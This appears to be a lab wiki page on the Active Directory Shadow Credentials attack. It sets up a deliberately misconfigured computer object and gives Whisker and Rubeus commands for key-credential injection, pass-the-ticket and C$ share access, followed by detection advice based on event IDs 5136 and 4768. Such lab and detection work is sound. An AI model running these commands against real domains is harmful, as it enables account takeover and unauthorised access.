<details><summary>Setting up a computer object vulnerable to Shadow Credentials</summary>

1. On an Active Directory server, create a new computer object  
  
2. Double click the new computer object > Security tab > Assign Everyone Full control  
  
3. Member of tab > assign Domain Admin to the computer object  

</details>
  
<details><summary>Attacking computer object vulnerable to Shadow Credentials</summary>

1. On Attacker PC, use whisker:  
`whisker.exe add /target:SHADOWCREDSVICT$`  
  
2. Follow the exact command generated from Whisker. This will output the computer account's NTLM hash.  
  
Copy the NTLM hash, run the Rubeus command below, then go to Step 3.    
  
`rubeus.exe asktgt /domain:<domain name> /user:<username> /rc4:<hash> /ptt`

3. Access victim's C$ folder using the command below:  
  
`dir \\<victim>\C$`
  
4. Cleanup with command below:  
  
`whisker.exe clear /target:SHADOWCREDSVICT$`  
  
![image](uploads/a4f5d5aeea102e7bfcc5fc6494b29987/image.png)

</details>

<details><summary>Detecting Shadow Credentials Attack</summary>

1. If a SACL is configured to audit Active Directory object modifications for the targeted account, the “Directory service object was modified” event (5136) can indicate anomalous behavior if the subject changing the msDS-KeyCredentialLink is not the Azure AD Connect synchronization account or the ADFS service account, which will typically act as the Key Provisioning Server and legitimately modify this attribute for users.

2. If PKINIT authentication is not common in the environment or not common for the target account, the “Kerberos authentication ticket (TGT) was requested” event (4768) can indicate anomalous behavior when the Certificate Information attributes are not blank.
  
**References:**  
https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ab  

</details>